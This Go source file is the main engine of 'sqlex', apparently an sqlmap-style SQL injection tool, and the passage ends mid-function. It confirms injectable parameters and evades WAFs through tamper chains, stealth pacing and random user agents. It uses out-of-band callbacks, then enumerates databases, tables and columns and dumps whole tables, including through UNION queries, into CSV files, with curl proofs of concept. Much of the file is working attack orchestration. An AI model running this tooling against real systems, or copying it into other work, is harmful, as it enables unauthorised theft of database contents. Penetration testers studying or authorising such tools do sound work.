package engine

import (
	"context"
	"fmt"
	"net/http"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/SobhanYasami/sqlex/internal/config"
	"github.com/SobhanYasami/sqlex/internal/detection"
	"github.com/SobhanYasami/sqlex/internal/enumeration"
	"github.com/SobhanYasami/sqlex/internal/extract"
	"github.com/SobhanYasami/sqlex/internal/inject"
	"github.com/SobhanYasami/sqlex/internal/oast"
	"github.com/SobhanYasami/sqlex/internal/payloads"
	"github.com/SobhanYasami/sqlex/internal/report"
	"github.com/SobhanYasami/sqlex/internal/request"
	"github.com/SobhanYasami/sqlex/internal/session"
	"github.com/SobhanYasami/sqlex/internal/tamper"
	"github.com/SobhanYasami/sqlex/internal/throttle"
	"github.com/SobhanYasami/sqlex/internal/union"
	"github.com/SobhanYasami/sqlex/internal/utils"
	"github.com/SobhanYasami/sqlex/internal/waf"
	"github.com/fatih/color"
)

// Version is stamped by cmd/sqlex at startup and used in JSONL findings.
var Version = "dev"

var (
	bold   = color.New(color.Bold)
	green  = color.New(color.FgGreen, color.Bold)
	yellow = color.New(color.FgYellow, color.Bold)
	red    = color.New(color.FgRed, color.Bold)
	cyan   = color.New(color.FgCyan, color.Bold)
)

// Engine orchestrates the full injection + enumeration flow.
type Engine struct {
	cfg    *config.Config
	rs     *config.RunState
	sess   *session.Session
	client *request.Client
	enum   *enumeration.Enumerator
	// Found reports whether any injection was confirmed; the CLI turns this
	// into an exit code so sqlex can gate a pipeline.
	Found        bool
	start        time.Time
	wafAnnounced bool
}

func New(cfg *config.Config) (*Engine, error) {
	rs := config.NewRunState()
	rs.IsJSON = cfg.IsJSON
	rs.IsXML = cfg.IsXML
	rs.IsMultipart = cfg.IsMultipart
	rs.TextOnly = cfg.TextOnly

	client, err := request.NewClient(cfg.Proxy, true, cfg.Timeout)
	if err != nil {
		return nil, fmt.Errorf("create client: %w", err)
	}

	sess := session.New()

	// Payload mutation chain (WAF evasion).
	chain, err := tamper.Parse(cfg.Tamper)
	if err != nil {
		return nil, err
	}
	rs.SetTamper(chain)

	// Request pacing / circuit breaker.
	topts := throttle.Options{
		Delay:    cfg.Delay,
		Jitter:   cfg.Jitter,
		RandomIP: cfg.RandomIP,
		Notify: func(msg string) {
			yellow.Fprintf(color.Output, "[THROTTLE] %s\n", msg)
		},
	}
	if cfg.Stealth {
		st := throttle.StealthOptions(cfg.Delay)
		st.Notify = topts.Notify
		topts = st
	}
	rs.Throttle = throttle.New(topts)

	return &Engine{
		cfg:    cfg,
		rs:     rs,
		sess:   sess,
		client: client,
		enum:   enumeration.New(sess),
		start:  time.Now(),
	}, nil
}

// Run is the main entrypoint: detect injection, then enumerate.
func (e *Engine) Run(ctx context.Context) error {
	cfg := e.cfg

	// Normalise DBMS name
	cfg.DBMS = utils.DBMSFullName(cfg.DBMS)

	// Build merged headers
	headers := buildHeaders(cfg)

	// Random user-agent
	if cfg.RandomAgent || cfg.MobileAgent {
		ua := payloads.RandomUA()
		if ua != "" {
			if headers == nil {
				headers = make(http.Header)
			}
			headers.Set("User-Agent", ua)
		}
		e.rs.RandomAgentHdr = headers
	}

	// Out-of-band client setup.
	if cfg.Technique&config.TechniqueOOB != 0 || cfg.OASTDomain != "" {
		if err := e.setupOAST(ctx); err != nil {
			yellow.Fprintf(color.Output, "[WARNING] OOB disabled: %s\n", err)
			cfg.Technique &^= config.TechniqueOOB
		}
	}

	if !e.rs.GetTamper().Empty() {
		cyan.Fprintf(color.Output, "[INFO] tamper chain: %s\n",
			strings.Join(e.rs.TamperNames(), " -> "))
	}

	// Session file paths
	method := "GET"
	if cfg.Data != "" {
		method = "POST"
	}
	fps, err := e.sess.GenerateFilepath(cfg.URL, method, cfg.Data, cfg.FlushSession)
	if err != nil {
		return fmt.Errorf("session init: %w", err)
	}
	if err := e.sess.Init(fps.Session); err != nil {
		return fmt.Errorf("session schema: %w", err)
	}
	sessionPath := fps.Session
	cfg.SessionDir = sessionPath

	// Extract injection points
	pts := utils.ExtractInjectionPoints(cfg.URL, cfg.Data, headersToStr(headers), cfg.Cookie)
	e.rs.IsJSON = pts.IsJSON
	e.rs.IsXML = pts.IsXML
	e.rs.IsMultipart = pts.IsMultipart

	// Existing payload count for resume detection
	payloadCount, _ := e.sess.PayloadCount(sessionPath)

	// Ordered injection types: custom markers first, then GET, POST, COOKIE, HEADER
	injectionOrder := orderedInjectionTypes(pts)

	injFound := false
	// Distinguish "target refused every request" from "target is not
	// injectable": the two need different exit codes and different next steps.
	attempted, unreachable := 0, 0
	var injResult *detection.InjectionResult

	for _, injType := range injectionOrder {
		params := pts.Points[injType]
		if len(params) == 0 {
			continue
		}

		for _, param := range params {
			// Filter to --test-parameter if set
			if cfg.Param != "" && !strings.EqualFold(param.Key, cfg.Param) &&
				!strings.Contains(param.Key, "*") {
				continue
			}

			paramAlreadyTested := payloadCount > 0

			attempted++
			basicRes, err := detection.BasicCheck(
				ctx, cfg, e.rs, e.client, param, injType, headers,
				payloadCount, paramAlreadyTested,
			)
			if err != nil {
				red.Fprintf(color.Error, "[ERROR] %s\n", err)
				unreachable++
				continue
			}

			base := basicRes.Base
			if base == nil {
				unreachable++
				continue
			}
			if !base.OK && base.ErrorMsg != "" {
				red.Fprintf(color.Error, "[ERROR] %s: %s\n", param.Key, base.ErrorMsg)
				unreachable++
				continue
			}

			if basicRes.IsResumed && basicRes.IsParameterTested {
				// Already tested this parameter in a prior session; skip basic check
			}

			e.announceWAF(basicRes.WAF)
			printParamInfo(param, injType, basicRes)

			res, err := detection.CheckInjections(
				ctx, cfg, e.rs, e.client, e.sess,
				base, param, headers, injType,
				basicRes.PossibleDBMS, sessionPath,
			)
			if err != nil {
				if ctx.Err() != nil {
					return ctx.Err()
				}
				continue
			}
			if res == nil || !res.Vulnerable {
				yellow.Fprintf(color.Output, "[WARNING] parameter '%s' does not appear to be injectable\n", param.Key)
				continue
			}

			injResult = res
			injFound = true

			// Apply RunState from injection result
			e.rs.SetBackend(res.Backend)
			for k, v := range res.Vectors {
				e.rs.SetVector(k, v)
			}
			e.rs.MatchRatio = 0
			if res.MatchString != "" {
				e.rs.IsString = true
			}
			if len(res.Cases) > 0 {
				e.rs.Cases = res.Cases
			}

			e.Found = true
			printInjectionFound(res)
			e.emitFinding(res, injType, headers)
			break
		}
		if injFound {
			break
		}
	}

	if attempted > 0 && unreachable == attempted {
		e.printRunStats()
		return fmt.Errorf("target unreachable: every request to %s failed", cfg.URL)
	}

	if !injFound || injResult == nil {
		red.Fprintln(color.Output, "\n[CRITICAL] no injectable parameters found")
		e.printRunStats()
		if e.rs.WAF.Detected || e.rs.WAF.Blocked {
			yellow.Fprintf(color.Output,
				"[HINT] %s is in the request path. Retry with --auto-tamper, or --tamper %s --stealth\n",
				e.rs.WAF.Name, strings.Join(waf.SuggestTampers(e.rs.WAF.Name), ","))
		}
		return nil
	}

	// Resolve vector and vectorType for enumeration
	vector, vectorType := resolveVector(e.rs)
	if vectorType == "" && e.rs.GetVector("oob_vector") != "" && wantsEnumeration(cfg) {
		yellow.Fprintln(color.Output,
			"[WARNING] only an out-of-band vector is available; data extraction needs -t B, E or T")
		e.printRunStats()
		return nil
	}
	// Concurrency and a stopwatch do not mix: parallel requests that each ask
	// the DBMS to sleep queue behind one another, and a request that waited on
	// someone else's PG_SLEEP looks exactly like a request whose own condition
	// was true. Every extracted character then rests on a race.
	if vectorType == "time_vector" && cfg.Threads > 1 && wantsEnumeration(cfg) {
		yellow.Fprintf(color.Output,
			"[WARNING] --threads %d with a time-based vector: concurrent sleeps inflate each other's timing and corrupt inference; --threads 1 is the reliable setting\n",
			cfg.Threads)
	}
	base := injResult.Base
	attack01 := injResult.BooleanFalseAttack
	if attack01 == nil {
		attack01 = base
	}
	// Inference classifies each response against both reference pages, so the
	// true page has to survive detection too.
	e.rs.SetBooleanRefs(injResult.BooleanTrueAttack, attack01)
	param := injResult.Parameter
	injType := injResult.InjectionType

	// -- Enumerate --

	if cfg.UnionCols || cfg.UnionChar || cfg.UnionDump {
		e.probeUnionColumns(ctx, injResult, headers)
	}

	if cfg.GetBanner {
		res, err := e.enum.FetchBanner(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath)
		if err == nil && res.OK {
			green.Fprintf(color.Output, "[INFO] banner: '%s'\n", res.Result)
		} else {
			reportEnumFailure("--banner", res, err)
		}
	}

	if cfg.CurrentUser {
		res, err := e.enum.FetchCurrentUser(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath)
		if err == nil && res.OK {
			green.Fprintf(color.Output, "[INFO] current user: '%s'\n", res.Result)
		} else {
			reportEnumFailure("--current-user", res, err)
		}
	}

	if cfg.CurrentDB {
		res, err := e.enum.FetchCurrentDB(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath)
		if err == nil && res.OK {
			green.Fprintf(color.Output, "[INFO] current database: '%s'\n", res.Result)
		} else {
			reportEnumFailure("--current-db", res, err)
		}
	}

	if cfg.Hostname {
		res, err := e.enum.FetchHostname(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath)
		if err == nil && res.OK {
			green.Fprintf(color.Output, "[INFO] hostname: '%s'\n", res.Result)
		} else {
			reportEnumFailure("--hostname", res, err)
		}
	}

	if cfg.GetDBs {
		res, err := e.enum.FetchDBs(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath, cfg.StartLimit, cfg.StopLimit)
		if err != nil {
			red.Fprintf(color.Error, "[ERROR] --dbs: %s\n", err)
		} else if res.OK {
			cyan.Fprintln(color.Output, "[INFO] available databases:")
			for i, db := range res.Result {
				fmt.Fprintf(color.Output, "  [%d] %s\n", i+1, db)
			}
		}
	}

	// -D is optional. Every enumeration block below is gated on cfg.DB, so a run
	// like `-T users -C username,password --dump` with no -D used to fall through
	// all of them and exit 0 having asked the target nothing. Fill the gap with
	// the database the connection is already on, the way an interactive client
	// would resolve an unqualified table name.
	if cfg.DB == "" && (cfg.GetTables || cfg.GetColumns || cfg.CountOnly || cfg.Dump) {
		res, err := e.enum.FetchCurrentDB(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath)
		if err == nil && res.OK && res.Result != "" {
			cfg.DB = res.Result
			cyan.Fprintf(color.Output, "[INFO] no -D given, using current database '%s'\n", cfg.DB)
		} else {
			red.Fprintln(color.Error, "[ERROR] no -D given and the current database could not be read; re-run with -D <database>")
		}
	}

	if cfg.GetTables && cfg.DB != "" {
		res, err := e.enum.FetchTables(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath, cfg.DB, cfg.StartLimit, cfg.StopLimit)
		if err != nil {
			red.Fprintf(color.Error, "[ERROR] --tables: %s\n", err)
		} else if res.OK {
			cyan.Fprintf(color.Output, "[INFO] database '%s' tables:\n", cfg.DB)
			for i, tbl := range res.Result {
				fmt.Fprintf(color.Output, "  [%d] %s\n", i+1, tbl)
			}
		}
	}

	if cfg.GetColumns && cfg.DB != "" && cfg.Table != "" {
		res, err := e.enum.FetchColumns(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath, cfg.DB, cfg.Table, cfg.StartLimit, cfg.StopLimit)
		if err != nil {
			red.Fprintf(color.Error, "[ERROR] --columns: %s\n", err)
		} else if res.OK {
			cyan.Fprintf(color.Output, "[INFO] table '%s.%s' columns:\n", cfg.DB, cfg.Table)
			for i, col := range res.Result {
				fmt.Fprintf(color.Output, "  [%d] %s\n", i+1, col)
			}
		}
	}

	if cfg.CountOnly && cfg.DB != "" && cfg.Table != "" {
		n, err := e.enum.CountRecords(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath, cfg.DB, cfg.Table)
		if err != nil {
			red.Fprintf(color.Error, "[ERROR] --count: %s\n", err)
		} else {
			cyan.Fprintf(color.Output, "[INFO] table '%s.%s' has %d entries\n", cfg.DB, cfg.Table, n)
		}
	}

	if cfg.Dump && cfg.DB != "" && cfg.Table != "" {
		cols := utils.ToList(cfg.Columns)
		if len(cols) == 0 {
			// Fetch all columns first
			colRes, err := e.enum.FetchColumns(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath, cfg.DB, cfg.Table, 0, 0)
			if err == nil && colRes.OK {
				cols = colRes.Result
			}
		}
		if len(cols) == 0 {
			red.Fprintln(color.Error, "[ERROR] --dump: no columns found")
		} else {
			rows, err := e.enum.DumpTable(ctx, cfg, e.rs, e.client, base, attack01, headers, param, injType, vector, vectorType, sessionPath, cfg.DB, cfg.Table, cols, cfg.StartLimit, cfg.StopLimit)
			if err != nil {
				red.Fprintf(color.Error, "[ERROR] --dump: %s\n", err)
			} else if len(rows) > 0 {
				printTable(cfg.DB, cfg.Table, cols, rows)
				// Write CSV
				var csvRows [][]string
				for _, row := range rows {
					var r []string
					for _, c := range cols {
						r = append(r, row[c])
					}
					csvRows = append(csvRows, r)
				}
				if csvErr := e.sess.DumpToCSV(sessionPath, cfg.DB, cfg.Table, cols, csvRows); csvErr == nil {
					cyan.Fprintf(color.Output, "[INFO] data saved to CSV under session directory\n")
				}
			}
		}
	}

	e.printRunStats()
	return nil
}

// setupOAST creates the interactsh (or static collaborator) client.
func (e *Engine) setupOAST(ctx context.Context) error {
	cfg := e.cfg
	if cfg.OASTDomain != "" {
		e.rs.OAST = oast.NewStatic(cfg.OASTDomain)
		cyan.Fprintf(color.Output, "[INFO] OOB payloads will target '%s' (manual correlation)\n", cfg.OASTDomain)
		return nil
	}
	httpClient := &http.Client{Transport: e.client.HTTP.Transport, Timeout: 20 * time.Second}
	oc, err := oast.New(ctx, cfg.OASTServer, cfg.OASTToken, httpClient)
	if err != nil {
		return err
	}
	e.rs.OAST = oc
	cyan.Fprintf(color.Output, "[INFO] OOB domain: %s\n", oc.Domain())
	if oc.SelfTest(ctx, cfg.OASTTimeout) {
		e.rs.OASTVerified = true
		cyan.Fprintln(color.Output, "[INFO] OOB channel verified: a lookup from this host reached the collaborator")
	} else {
		yellow.Fprintln(color.Output,
			"[WARNING] OOB channel self-test produced no callback: the collaborator is unreachable or filtered from here, so a silent run proves nothing about the target")
	}
	return nil
}

// announceWAF prints the WAF verdict once and applies --auto-tamper.
func (e *Engine) announceWAF(res waf.Result) {
	if e.wafAnnounced {
		return
	}
	if !res.Detected && !res.Blocked {
		return
	}
	e.wafAnnounced = true
	if res.Detected {
		yellow.Fprintf(color.Output, "[WARNING] WAF/IPS detected: %s (%s)\n", res.Name, res.Evidence)
	} else {
		yellow.Fprintf(color.Output, "[WARNING] requests are being blocked by an unidentified WAF/IPS (%s)\n", res.Evidence)
	}
	if !e.cfg.AutoTamper || e.cfg.Tamper != "" {
		if e.rs.GetTamper().Empty() {
			yellow.Fprintf(color.Output, "[HINT] try --auto-tamper (suggested chain: %s)\n",
				strings.Join(res.Tampers, ","))
		}
		return
	}
	chain, err := tamper.Parse(strings.Join(res.Tampers, ","))
	if err != nil {
		return
	}
	e.rs.SetTamper(chain)
	e.rs.Throttle.Reset()
	green.Fprintf(color.Output, "[INFO] auto-tamper enabled: %s\n", strings.Join(chain.Names(), " -> "))
}

// emitFinding writes the JSONL record, optional markdown report, and prints a
// copy-pasteable curl proof of concept.
func (e *Engine) emitFinding(res *detection.InjectionResult, injType string, headers http.Header) {
	cfg := e.cfg
	f := report.New(Version)
	f.Target = cfg.URL
	f.Host = report.Host(cfg.URL)
	f.Method = "GET"
	if cfg.Data != "" {
		f.Method = "POST"
	}
	f.Parameter = res.Parameter.Key
	f.ParamType = injType
	f.Technique = res.PayloadType
	f.Title = res.Title
	f.DBMS = res.Backend
	f.Payload = res.Payload
	f.Vector = res.PreparedVector
	f.Tampers = e.rs.TamperNames()
	f.Confidence = res.Confidence
	if f.Confidence == "" {
		f.Confidence = "tentative"
	}
	f.Evidence = res.Evidence
	f.OOBDomain = res.OOBDomain
	if e.rs.WAF.Detected || e.rs.WAF.Blocked {
		f.WAF = e.rs.WAF.Name
	}
	f.Requests = e.rs.ReqCounter.Load()
	f.ElapsedSecs = time.Since(e.start).Seconds()

	f.SecondURL = cfg.SecondURL
	f.Invocation = report.Invocation(os.Args)

	// Rebuild the exact injected request for the PoC, plus a matched control
	// request whose only difference is that the injected condition is false.
	f.CurlPoC = e.buildPoC(res, injType, headers, res.Payload)
	if control := controlPayload(res, int(cfg.TimeSec.Seconds())); control != "" {
		f.CurlControl = e.buildPoC(res, injType, headers, control)
	}

	if res.Evidence != "" {
		fmt.Fprintf(color.Output, "  Evidence : %s\n", res.Evidence)
	}
	// Where the finding came from is worth saying on the console -- it explains
	// why the run was cheap -- but it is not evidence, so it is printed here
	// rather than folded into the field the report renders.
	if res.Resumed {
		fmt.Fprintf(color.Output, "  Source   : replayed from session file (no re-detection)\n")
	}
	bold.Fprintf(color.Output, "\n[POC] %s\n\n", f.CurlPoC)

	if cfg.OutputJSON != "" {
		if err := report.Append(cfg.OutputJSON, f); err != nil {
			red.Fprintf(color.Error, "[ERROR] --output-json: %s\n", err)
		} else {
			cyan.Fprintf(color.Output, "[INFO] finding appended to %s\n", cfg.OutputJSON)
		}
	}
	if cfg.ReportFile != "" {
		if err := report.WriteMarkdown(cfg.ReportFile, f); err != nil {
			red.Fprintf(color.Error, "[ERROR] --report: %s\n", err)
		} else {
			cyan.Fprintf(color.Output, "[INFO] markdown report written to %s\n", cfg.ReportFile)
		}
	}
}

// reportEnumFailure explains why a requested identity lookup produced nothing.
//
// These four steps used to swallow both the error and an empty result, so a run
// asked for --banner and got silence: no value, no reason, no indication the
// flag had been honoured at all. Every other enumeration step reports its
// failures, and a blind extraction has too many ways to come back empty --
// unreadable view, unsupported payload for the back end, a length probe that
// found no answer -- for "nothing printed" to be a usable outcome.
func reportEnumFailure(flag string, res extract.PayloadResponse, err error) {
	switch {
	case err != nil:
		red.Fprintf(color.Error, "[ERROR] %s: %s\n", flag, err)
	case res.Error != "":
		yellow.Fprintf(color.Output, "[WARNING] %s: %s\n", flag, res.Error)
	default:
		yellow.Fprintf(color.Output, "[WARNING] %s: no value returned\n", flag)
	}
}

// buildPoC renders one reproducible request for the given payload.
func (e *Engine) buildPoC(res *detection.InjectionResult, injType string, headers http.Header, payload string) string {
	cfg := e.cfg
	pocURL, pocData := cfg.URL, cfg.Data
	pocHeaders := headers.Clone()
	if pocHeaders == nil {
		pocHeaders = make(http.Header)
	}
	method := "GET"
	if cfg.Data != "" {
		method = "POST"
	}
	if c := e.rs.GetTamper(); !c.Empty() {
		payload = c.Apply(payload)
	}
	switch injType {
	case "GET":
		pocURL = utils.PrepareAttackRequest(cfg.URL, payload, res.Parameter, injType,
			e.rs.IsJSON, e.rs.IsMultipart, e.rs.IsXML, cfg.SkipURLEnc, res.Backend)
	case "POST":
		pocData = utils.PrepareAttackRequest(cfg.Data, payload, res.Parameter, injType,
			e.rs.IsJSON, e.rs.IsMultipart, e.rs.IsXML, cfg.SkipURLEnc, res.Backend)
	case "COOKIE", "HEADER":
		hdrStr := utils.PrepareAttackRequest(headersToStr(headers), payload, res.Parameter, injType,
			e.rs.IsJSON, e.rs.IsMultipart, e.rs.IsXML, cfg.SkipURLEnc, res.Backend)
		pocHeaders = strToHeaders(hdrStr)
	}
	return report.Curl(method, pocURL, pocData, pocHeaders)
}

// controlPayload renders the same vector with a condition that is false, so a
// triager can diff the two responses. Returns "" when the technique has no
// meaningful control request.
func controlPayload(res *detection.InjectionResult, sleepSec int) string {
	if res.PreparedVector == "" || !strings.Contains(res.PreparedVector, "[INFERENCE]") {
		return ""
	}
	switch res.PayloadType {
	case "boolean-based blind", "error-based":
		return strings.ReplaceAll(res.PreparedVector, "[INFERENCE]", "1=2")
	case "time-based blind", "stacked queries":
		p := strings.ReplaceAll(res.PreparedVector, "[INFERENCE]", "1=2")
		return strings.ReplaceAll(p, "[SLEEPTIME]", fmt.Sprintf("%d", sleepSec))
	}
	return ""
}

// printRunStats summarises request volume and blocking for the operator.
func (e *Engine) printRunStats() {
	reqs, blocked, limited := e.rs.Throttle.Stats()
	if reqs == 0 {
		reqs = e.rs.ReqCounter.Load()
	}
	fmt.Fprintf(color.Output, "\n[STATS] %d requests in %.1fs", reqs, time.Since(e.start).Seconds())
	if blocked > 0 {
		yellow.Fprintf(color.Output, " | %d blocked", blocked)
	}
	if limited > 0 {
		yellow.Fprintf(color.Output, " | %d rate-limited", limited)
	}
	fmt.Fprintln(color.Output)
	if reason := e.rs.Throttle.Tripped(); reason != "" {
		red.Fprintf(color.Output, "[ABORTED] %s — stop and change source IP or tamper chain before continuing\n", reason)
	}
}

// wantsEnumeration reports whether the operator asked for any data extraction.
func wantsEnumeration(cfg *config.Config) bool {
	return cfg.GetBanner || cfg.CurrentUser || cfg.CurrentDB || cfg.Hostname ||
		cfg.GetDBs || cfg.GetTables || cfg.GetColumns || cfg.Dump || cfg.CountOnly ||
		cfg.UnionCols || cfg.UnionChar || cfg.UnionDump
}

// probeUnionColumns runs the UNION/ORDER BY column-count ramps and reports
// them. It is deliberately separate from the inference-based enumeration
// below: it needs no boolean oracle to read data, only the confirmed break-out
// from detection, so it still works on a target where extraction would be too
// slow to be worth running.
func (e *Engine) probeUnionColumns(ctx context.Context, injResult *detection.InjectionResult, headers http.Header) {
	cfg := e.cfg
	prefix, suffix := injResult.Prefix, injResult.Suffix
	if prefix == "" && suffix == "" {
		yellow.Fprintln(color.Output,
			"[WARNING] --union-cols: no break-out recorded for this vector; re-run with --flush-session")
		return
	}
	uctx := union.Ctx{
		Inject: inject.InjectCtx{
			URL:           cfg.URL,
			Data:          cfg.Data,
			Headers:       headers,
			Parameter:     injResult.Parameter,
			InjectionType: injResult.InjectionType,
			IsMultipart:   e.rs.IsMultipart,
			IsJSON:        e.rs.IsJSON,
			IsXML:         e.rs.IsXML,
			Backend:       injResult.Backend,
		},
		Base:     injResult.Base,
		TrueRef:  injResult.BooleanTrueAttack,
		FalseRef: injResult.BooleanFalseAttack,
		Prefix:   prefix,
		Suffix:   suffix,
		Backend:  injResult.Backend,
		TextOnly: e.rs.TextOnly,
		MaxCols:  cfg.UnionColsMax,
	}
	res, err := union.Detect(ctx, cfg, e.rs, e.client, uctx)
	if err != nil {
		red.Fprintf(color.Error, "[ERROR] --union-cols: %s\n", err)
		return
	}
	if cfg.Verbose >= 2 {
		for _, pr := range res.Probes {
			status := "rejected"
			if pr.Accepted {
				status = "accepted"
			}
			note := pr.Note
			if note != "" {
				note = " (" + note + ")"
			}
			fmt.Fprintf(color.Output, "  [PROBE] %-46s HTTP %d %6d bytes  %s%s\n",
				pr.Payload, pr.Status, pr.Length, status, note)
		}
	}
	if res.Count == 0 {
		yellow.Fprintf(color.Output,
			"[WARNING] --union-cols: no column count up to %d\n",
			maxOr(cfg.UnionColsMax, union.DefaultMaxColumns))
		if res.OrderByRanOut {
			yellow.Fprintln(color.Output,
				"[WARNING] every ORDER BY ordinal was accepted, so the ramp never found a boundary; the ordinal is probably being parsed as an expression, not a column position")
		}
		if res.NoComment {
			yellow.Fprintf(color.Output,
				"[HINT] the confirmed vector ends with %q, not a comment: the rest of the original statement still follows the injection point and no UNION will parse ahead of it. Retry with --suffix '-- ' (or '#').\n",
				injResult.Suffix)
		}
		return
	}
	green.Fprintf(color.Output, "[INFO] query returns %d columns\n", res.Count)
	switch {
	case res.Agree():
		cyan.Fprintf(color.Output,
			"[INFO] confirmed by both ramps: UNION SELECT padding = %d, highest in-range ORDER BY ordinal = %d\n",
			res.UnionCount, res.OrderByCount)
	case res.UnionCount > 0 && res.OrderByCount > 0:
		yellow.Fprintf(color.Output,
			"[WARNING] ramps disagree: UNION says %d, ORDER BY says %d; trusting UNION, which returns the row\n",
			res.UnionCount, res.OrderByCount)
	case res.UnionCount > 0:
		cyan.Fprintln(color.Output, "[INFO] ORDER BY ramp inconclusive; count is from the UNION ramp alone")
	default:
		yellow.Fprintln(color.Output,
			"[WARNING] UNION ramp never parsed; count is from the ORDER BY ramp alone and is unverified")
		if res.NoComment {
			yellow.Fprintf(color.Output,
				"[HINT] the confirmed vector ends with %q, not a comment; retry with --suffix '-- ' so the UNION is not followed by the rest of the original statement\n",
				injResult.Suffix)
		}
	}
	cyan.Fprintf(color.Output, "[INFO] union payload: %s\n", res.Payload)

	if cfg.UnionChar || cfg.UnionDump {
		e.probeUnionTextColumn(ctx, uctx, res.Count)
	}
}

// probeUnionTextColumn is step two: which of the counted columns can actually
// carry a string back out. Split from the count so the count still prints when
// this half finds nothing.
func (e *Engine) probeUnionTextColumn(ctx context.Context, uctx union.Ctx, cols int) {
	cfg := e.cfg
	tres, err := union.DetectTextColumn(ctx, cfg, e.rs, e.client, uctx, cols, cfg.UnionValue)
	if err != nil {
		red.Fprintf(color.Error, "[ERROR] --union-char: %s\n", err)
		return
	}
	if cfg.Verbose >= 2 {
		for _, p := range tres.Probes {
			state := "rejected"
			switch {
			case p.Visible:
				state = "visible"
			case p.Parsed:
				state = "parsed"
			}
			note := p.Note
			if note != "" {
				note = " (" + note + ")"
			}
			fmt.Fprintf(color.Output, "  [PROBE] col %-2d %-52s HTTP %d %6d bytes  %s%s\n",
				p.Position, truncateMid(p.Payload, 52), p.Status, p.Length, state, note)
		}
	}
	if len(tres.Columns) == 0 {
		yellow.Fprintf(color.Output,
			"[WARNING] --union-char: no column carried the string '%s' back into the response\n", tres.Value)
		if len(tres.ParsedOnly) > 0 {
			yellow.Fprintf(color.Output,
				"[WARNING] %s accepted the string but the application never rendered it; this endpoint cannot carry data out of those positions\n",
				pluralCols(tres.ParsedOnly))
		}
		return
	}
	green.Fprintf(color.Output, "[INFO] %s %s string data (value '%s' rendered in the response)\n",
		pluralCols(tres.Columns), verbCarry(tres.Columns), tres.Value)
	if len(tres.ParsedOnly) > 0 {
		cyan.Fprintf(color.Output,
			"[INFO] %s accepted the string but %s not rendered\n",
			pluralCols(tres.ParsedOnly), verbBe(tres.ParsedOnly))
	}
	cyan.Fprintf(color.Output, "[INFO] union payload: %s\n", tres.Payload)

	if cfg.UnionDump {
		e.unionDump(ctx, uctx, tres.Columns[0], cols)
	}
}

// unionDump is step three: read the rows out through the UNION. Unlike every
// other extraction path in sqlex this is not inference — it is one request that
// returns the whole table, which is the entire point of a UNION attack.
func (e *Engine) unionDump(ctx context.Context, uctx union.Ctx, position, width int) {
	cfg := e.cfg
	if cfg.Table == "" {
		red.Fprintln(color.Error, "[ERROR] --union-dump: name the table with -T")
		return
	}
	dumpCols := utils.ToList(cfg.Columns)
	if len(dumpCols) == 0 {
		red.Fprintln(color.Error, "[ERROR] --union-dump: name the columns with -C")
		return
	}
	dres, err := union.DumpTable(ctx, cfg, e.rs, e.client, uctx, cfg.Table, dumpCols, position, width)
	if err != nil {
		red.Fprintf(color.Error, "[ERROR] --union-dump: %s\n", err)
		return
	}
	cyan.Fprintf(color.Output, "[INFO] union payload: %s\n", dres.Payload)
	rows := make([]map[string]string, 0, len(dres.Rows))
	for _, r := range dres.Rows {
		m := make(map[string]string, len(dumpCols))
		for i, c := range dumpCols {
			m[c] = r[i]
		}
		rows = append(rows, m)
	}
	printTable("", cfg.Table, dumpCols, rows)
	green.Fprintf(color.Output, "[INFO] %d rows read through column %d in a single request\n",
		len(dres.Rows), position)
	if dres.Truncated > 0 {
		yellow.Fprintf(color.Output,
			"[WARNING] %d fenced row(s) did not split into %d fields and were skipped; a value may contain the separator\n",
			dres.Truncated, len(dumpCols))
	}
	var csvRows [][]string
	csvRows = append(csvRows, dres.Rows...)
	if err := e.sess.DumpToCSV(cfg.SessionDir, "", cfg.Table, dumpCols, csvRows); err == nil {
		cyan.Fprintln(color.Output, "[INFO] data saved to CSV under session directory")
	}
}

// pluralCols renders "column 2" or "columns 2, 3, 4".
func pluralCols(ns []int) string {
	if len(ns) == 1 {
		return "column " + strconv.Itoa(ns[0])
	}
	return "columns " + joinInts(ns)
}

func verbCarry(ns []int) string {
	if len(ns) == 1 {
		return "carries"
	}
	return "carry"
}

func verbBe(ns []int) string {
	if len(ns) == 1 {
		return "was"
	}
	return "were"
}

func joinInts(ns []int) string {
	parts := make([]string, len(ns))
	for i, n := range ns {
		parts[i] = strconv.Itoa(n)
	}
	return strings.Join(parts, ", ")
}

// truncateMid shortens a long padded payload from the middle, which keeps both
// the leading break-out and the trailing comment visible.
func truncateMid(s string, n int) string {
	if len(s) <= n || n < 8 {
		return s
	}
	head := (n - 1) / 2
	tail := n - 1 - head
	return s[:head] + "…" + s[len(s)-tail:]
}

func maxOr(v, fallback int) int {
	if v <= 0 {
		return fallback
	}
	return v
}

// buildHeaders merges cfg.Headers and cfg.Cookie into a single http.Header.
func buildHeaders(cfg *config.Config) http.Header {
	h := make(http.Header)
	for k, vs := range cfg.Headers {
		for _, v := range vs {
			h.Add(k, v)
		}
	}
	if cfg.Cookie != "" {
		cookie := cfg.Cookie
		if idx := strings.Index(cookie, ":"); idx >= 0 {
			cookie = strings.TrimSpace(cookie[idx+1:])
		}
		h.Set("Cookie", cookie)
	}
	return h
}

// headersToStr converts http.Header to the newline-separated "Key: Value" format
// expected by ExtractInjectionPoints.
func headersToStr(h http.Header) string {
	var sb strings.Builder
	for k, vs := range h {
		for _, v := range vs {
			sb.WriteString(k)
			sb.WriteString(": ")
			sb.WriteString(v)
			sb.WriteString("\n")
		}
	}
	return sb.String()
}

// strToHeaders parses newline-separated "Key: Value" text into an http.Header.
func strToHeaders(s string) http.Header {
	h := make(http.Header)
	for _, line := range strings.Split(s, "\n") {
		line = strings.TrimSpace(line)
		idx := strings.Index(line, ":")
		if idx < 0 {
			continue
		}
		h.Add(strings.TrimSpace(line[:idx]), strings.TrimSpace(line[idx+1:]))
